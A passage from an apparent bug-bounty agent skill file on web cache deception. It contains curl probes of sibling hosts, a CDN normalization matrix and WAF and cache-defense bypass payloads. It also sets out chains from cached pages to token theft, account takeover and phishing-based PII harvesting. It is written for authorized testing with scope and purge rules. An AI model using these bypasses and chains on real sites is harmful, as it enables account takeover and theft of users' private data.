# Age growth after the warm request
for i in 1 2 3 4; do
  curl -sS -o /dev/null -D /tmp/wcd_ttl.h "$T$U"
  printf 't+%ss ' "$((i*5))"
  grep -iE '^(age|x-cache|cf-cache-status):' /tmp/wcd_ttl.h | tr '\n' ' '
  echo
  sleep 5
done
```

- `Age` climbing until the entry disappears measures the TTL for that POP.
- A short TTL is not a dead end: an automated victim fetch or a long-TTL static-prefix path can hold
  the entry, and cache-buster handling differs per CDN (`synack-024`); measure the key behavior
  before building a maintenance loop.
- Region: fetch from the egress you expect the victim to use. A HIT in one POP and a MISS in another
  is normal; say which one you tested.
- Purge: use the program's documented purge path or the CDN dashboard you are authorized to use. A
  peer URL with a unique buster is not a purge; the entry you created remains until TTL.

## Test 11: Adjacent hosts and API JSON

Cache configuration is per host and per route, and a finding on one host often has siblings.

```bash
for H in api mobile help assets static staging canary; do
  printf '%-34s ' "https://$H.target.example/account/x.css"
  curl -sS -o /dev/null -D /tmp/wcd_host.h -w 'status=%{http_code} ' \
    "https://$H.target.example/account/x.css" 2>/dev/null || printf 'unreachable '
  grep -iE '^(cf-cache-status|x-cache|x-proxy-cache|age):' /tmp/wcd_host.h | tr -d '\r' | tr '\n' ' '
  echo
done
```

- Mobile endpoints sometimes disable cache headers while sitting behind the same edge; test the
  `/mobile` equivalents of the same pages.
- A cacheable JSON response with user data (`Cache-Control: public` on `/api/*`) is the JSON form of
  the same bug; check whether an unkeyed input lets you choose the body, and hand that shape to
  `cache-poisoning`.

## CDN and proxy normalization matrix

| CDN or proxy | Path decoding | Dot-segment resolution | Delimiter handling | Deception technique |
|---|---|---|---|---|
| Cloudflare | Single URL decode | Resolves `..` before routing | Semicolons preserved in the key | Append `/x.css`; an extension rule triggers caching |
| Akamai | Configurable per property | Resolves `..` pre-origin | Matrix params `;key=val` forwarded | Property Manager rules: test each extension with the debug header |
| Fastly | VCL-driven, single decode | VCL controls normalization | A VCL regex may miss encoded delimiters | Test `%2f` versus `/`; look for a purge surface |
| CloudFront | Single decode, preserves `%2F` | Does not resolve `..` by default | Query forwarding per behavior | `/static/..%2faccount`: forward the traversal to the origin |
| Varnish | No decode by default | VCL `regsub` may normalize | Strips nothing unless VCL says so | `/account/x.css` when `beresp` strips `Set-Cookie` |
| Nginx proxy cache | Normalizes `//` to `/`, decodes `%2F` | Resolves `..` in some configs | Backslash normalized in some configs | `proxy_cache_key` misconfig keys on the decoded path |
| Apache Traffic Server | Preserves URL fragments (CVE-2021-27577) | `#` forwarded to the origin | Fragments in the key differ from the forwarded URL | `/path#/admin`: the cache keys `/path`, the origin gets the fragment |
| GCP Classic ALB | Does not strip a bare CR from the method | Normalizes the key, forwards raw bytes | A bare CR after the verb passes through | `GET` + CR + ` /index.html` answers 501 cached under the key |
| Azure CDN (Standard) | Single decode | Resolves `..` | `Authorization` on Azure Storage gives 403 | `Authorization: garbage` gives a cached 403 that blocks downloads |
| IIS | Decodes `%2f`, treats `\` as `/` | Resolves `..;/` as a path parameter | Semicolons as matrix params | `/account\settings.css` or `/account/..;/static/x.css` |

## Defense-bypass pairs

| Defense | Bypass | Evidence to capture |
|---|---|---|
| Extension whitelist (`.css`, `.js` only) | Uncommon cached extensions: `.map`, `.webmanifest`, `.avif`, `.webp`, `.wasm`, `.ico`, `.txt`, `.xml`, `.mp4`; `.json` on some edge page rules | The extension list that produced a HIT with a marker |
| `Cache-Control: private` on dynamic pages | A 404 handler returns personalized HTML without `Cache-Control`, so the edge default applies | The 404 body with a marker and no cache directive |
| Single-pass normalization | Double-encode: `%252F` decodes to `%2F` then `/`; the cache decodes once, the origin twice; `%25%32%46` is the variant | The request pair whose clean read returns the marker |
| Path blocked by a WAF or route guard | Static-prefix traversal: `/static/..%2f..%2faccount`; the edge keys the prefix and the origin resolves the target | The traversal URL, its status and its cache header |
| `Vary: Cookie` on all responses | Endpoints where `Vary` is missing or only `Accept-Encoding`: error pages, JSON APIs, health checks | The response without `Vary` and the cross-user read |
| Semicolon stripped by the CDN | Encoded semicolon `%3b` or a matrix param `..;/`; some CDNs decode selectively | The variant the origin routes and the edge stores |
| CDN rejects `%00` | Substitute `%0a`, `%0d` or `%09`; each edge handles control bytes differently | The variant that reaches the route |
| Origin 404s an unknown extension | `%23` (encoded `#`) before the extension: the origin strips the fragment and returns the page | The 404 or 200 body with the marker |
| Short cache TTL | Automate the victim fetch, or target a long-TTL static-prefix path | The TTL measurement and the maintained entry |
| Content-Type-based caching | Force `Accept: text/css` on a page that answers `text/html`; the edge's type check may use the requested type | The request with the forced type and the cache header |
| HSTS or forced HTTPS | `X-Forwarded-Proto: http` triggers a cached redirect loop; the loop is the damage, and the owner is `cache-poisoning` | The cached redirect chain, handed over as a poisoning finding |

## Chain to impact

| Chain | Steps | Impact and what proves it |
|---|---|---|
| Deception to CSRF token theft to state change | Cache the page with the victim's CSRF token, extract it, replay it against a state-changing endpoint | A write as the victim; prove with your own account's state change |
| Deception to session token to account takeover | Cache a page whose body embeds the session or JWT (`__INITIAL_STATE__`, a bootstrap JSON), replay it | A session accepted as the victim; prove the replay with a clean profile |
| Deception to API key theft | Cache `/developer/keys` or `/api/integrations` and extract a static token | Token accepted at an API; prove with one call and no further use |
| Deception to OAuth code exposure | A post-auth redirect lands on a cacheable URL with `code=` in the body or query | A valid code; the OAuth owner validates the exchange |
| Deception plus XSS | An XSS payload on a static-extension path is cached and served to every requester during the TTL | Mass script execution; the XSS owner proves the sink, this skill proves the storage |
| Deception plus desync | A smuggled request seeds a victim-targeted URL into the cache | Persistent deception; `http-desync-and-cache` owns the seeding and the safety rules |
| Deception to PII mass harvest | One deception URL per victim, phished at scale, harvested inside the TTL | Per-victim PII; authorization and no-real-user rules decide whether this is testable |
| Deception plus subdomain takeover | The static domain holding the cache is taken over, so the attacker controls what is served | Cached script from a trusted origin; the takeover owner supplies the host |
| Deception to admin data | A cached URL fetched by an admin leaks admin data to an unauthenticated requester | Another principal's admin data; the strongest form |

## Validation

1. Account A's deception URL, fetched with account A's session in a browser, stores a body that
   carries account A's marker.
2. The same URL fetched with no cookie returns account A's marker plus an edge hit (`HIT`, `Age`) and
   the origin's content type.
3. Account B has a different marker at the same URL, so the body is per-user rather than public.
4. The negative control: a cache-busted URL MISSes and returns no marker, so the edge key and the
   marker path are understood.
5. The entry is not a browser cache and not your own second request: a different client and, where
   possible, a different egress fetched it.
6. TTL and region are recorded, and the test entry is purged or a purge path is named.
7. The delivery URL and the lure that would reach a victim are stated, without claiming a real
   victim was used.

## False positives

- The response carries no user-specific data; the cached page is generic and there is no impact.
- `Cache-Control: private`, `no-store` or `Vary: Cookie` is honored by every layer end to end.
- The HIT came from your own browser cache, not the shared cache. Use a second client, a clean
  profile, and a different egress where possible.
- The origin 404s the deception URL and you mistook a cached 404 for a success; a 404 with no
  principal marker is not the finding.
- `Vary: Cookie` is respected, so each user has a separate key and there is no cross-user delivery.
- The response includes `Set-Cookie`; default Cloudflare and Varnish policies refuse to cache it, and
  a HIT on a static-looking path does not mean the dynamic path is cached.
- The "victim" page you read was actually fetched with your own cookie: check the captured request's
  `Cookie` header before believing the read.
- The buster did not change the key, so you were reading the same entry all along.
- A shared cache HIT on a public page is not deception; the marker comparison decides.
- Triager pushback "the victim must click a link": that is the class's delivery model, not a
  false positive; preempt it with a plausible lure and state the per-victim URL.
- Triager pushback "the CDN config is by design": point to the cross-user exposure; the design label
  is not the impact.
- Another cache layer (origin micro-cache, framework cache) serving the body is a different owner;
  name the layer you proved.

## Evidence bar

The recorder needs a cross-user read, not a cache HIT. In captures:

- The warm request with account A's cookie (raw request and response), and the clean request without
  it (raw request and response), both with `Date` timestamps inside the TTL.
- The edge evidence: hit class, `Age` progression, and the origin headers (`Cache-Control`, `Vary`,
  `Content-Type`) side by side.
- The marker comparison: account A's value in the clean read, account B's different value at the same
  URL, and the redacted shape of both.
- The negative control: cache-busted URL MISS with no marker.
- The URL that was actually delivered, and the delivery model (per-victim link).
- TTL measurement, the region or POP tested, and the purge or purge path.
- For a chain: the token extracted from the cached body and the replay that accepted it, with
  authorization for that replay.

Rejected as evidence: a HIT with a generic body, a second request with your own cookie, a browser
cache HIT, a cached 404 with no data, a body you fetched before the victim's request, "Age grew"
without a cross-session read, and a public page presented as a leak.

## Platform execution path

1. `chain-building` with `vulnclass="web-cache-deception"` for the chain skeleton and the proof
   bar before spending a round.
2. `program_intel` with `action="scope"` and the platform and handle to confirm every host in the
   sweep is in scope; `action="detail"` when severity is contested.
3. `traffic_search` with `host`, `contains` and `body_contains` to find the authenticated response
   already captured, then `traffic_get` with the row `id` for the raw pair; `traffic_blob` when a
   captured JS or HTML body is needed for a token shape. Reuse before re-sending.
4. `obsidra_test_account` with `action="plan"` then `action="register"` for account A and account B;
   `action="reveal"` for the credentials. Two identities are the proof.
5. `browser_session` `action="open"` for a victim lease, log account A in, then `action="navigate"`
   to the delivery URL; a second clean profile is the control; `action="screenshot"` for the rendered
   evidence.
6. `record_fact` per verdict, one summarising fact per sink: `summary` is the conclusion, `detail`
   the URL, the delimiter and the header pair, `evidence` the one-line read with the marker shape,
   `confidence` `observed` or `inferred`.
7. `report_finding` with `vulnclass`, a `name` naming the sink and the cache rule, `severity`,
   `summary`, `evidence` (warm and clean pairs, marker comparison, TTL), `description` (root cause:
   which two parsers disagree), `impact` (the data reached) and `remediation`.
8. `bind_finding_traffic` with the `finding_id` from `report_finding` and `traffic_refs` roles
   `baseline` (the warm fetch), `proof` (the clean fetch) and `verification` (the account B control);
   then `get_finding_traffic` and `update_finding_report` with the version actually read.
9. `honeypot_check` before a broad sweep on an unfamiliar host; `prove_goal` or `goal_met` only when
   another principal's data was read, not when a HIT appears.

## Corpus basis

Mechanisms above that come from a public write-up, with the record id in `WRITEUP-CORPUS.jsonl`:

| Id | What it establishes here |
|---|---|
| `vendor-001` | Cache key and cache rules are computed by a different URL parser than the origin's endpoint mapper; delimiters are implementation-defined, so one character can end the cacheable path for the cache while the origin sees the sensitive path. This is the premise of the whole differential, and the reason Test 5 sweeps delimiters instead of assuming one. |
| `vendor-009` | A path-prefix cache rule plus an encoded traversal: the CDN did not decode `%2F..%2F` while the origin did, so a URL under a public prefix resolved to a sensitive API and its authenticated response was stored, token included. Test 6's prefix traversal and Test 9's token-marker choice follow from it. |
| `synack-024` | A cache keys only some request parts; iterate the request parts to learn what is keyed, then confirm the response reaches a second client. Cache busters fail on some CDNs. Test 7 and the `cache-poisoning` boundary come from this record. |
| `vendor-028` | A cache can store a body while excluding a controlling header (selective header exclusion), so a header the origin sends does not protect the cached copy. Test 8's header-trust questions follow. |
| `synack-063` | Subdomain takeover plus cookie scope: script on a same-site origin reaches parent-domain cookies. The takeover delivery row of the chain table follows. |
| `vendor-004` | Analysis without a test is how classes get written off: a top researcher reasoned that a class was unexploitable and was wrong. That is why every delimiter and normalization row is run and recorded, not reasoned about. |

## Pro tips

1. Two independent sessions always: one authenticated (victim), one clean (attacker), different IPs
   where possible.
2. `Age` growing across requests is the cleanest signal that the edge is serving from store.
3. Pages that render `window.__INITIAL_STATE__` in HTML are the best sinks; they dump the whole user
   object in one body.
4. Delimiter and normalization bugs beat a plain `.css` probe on modern edges; run them in the same
   sweep and keep the pass table.
5. "Cache Everything" page rules are the single biggest source; look for unusual extensions that
   cache, then work backwards to the rule.
6. If `Vary: Cookie` is set everywhere, move on; cross-user delivery is unlikely without a CDN
   misconfiguration or an endpoint that omits `Vary`.
7. Purge the test URL after the proof and note it in the report.
8. CDN POPs cache independently; a HIT in one region may be a MISS in another. Confirm from the
   region you expect the victim to use.
9. Personalized 404 pages are the most overlooked sink; when the origin returns a 404 with the
   username or navigation state, treat it as a cacheable private page.
10. Use a unique cache-buster while exploring so production entries are not polluted, and remove it
    only for the final cross-user confirmation.
11. After one path, sweep every host under the same edge: `api`, `mobile`, `help`, and any static
    host. Each may have a different rule and a different 404 handler.
12. When the edge caches on content type instead of extension, look for endpoints returning JSON with
    `Cache-Control: public`; a cached API response with user data is the JSON form of the same bug.
13. Keep the boundary straight in the report: a body you chose is `cache-poisoning`; a victim's body
    you read is this skill; a desync that seeds the entry is `http-desync-and-cache`.

## Summary

Web cache deception turns a key-versus-routing differential into authenticated-data exfiltration.
Fingerprint the edge, inventory pages with markers, sweep extensions, delimiters and normalization,
manipulate the key, then prove cross-user delivery with two identities and a clean read. The report
lives on three facts: which two parsers disagree, the exact URL that proves it, and which principal's
data the clean read returned. A body the attacker chose is `cache-poisoning`; a desync that seeds a
cache entry is `http-desync-and-cache`; this skill owns the key-versus-routing case.
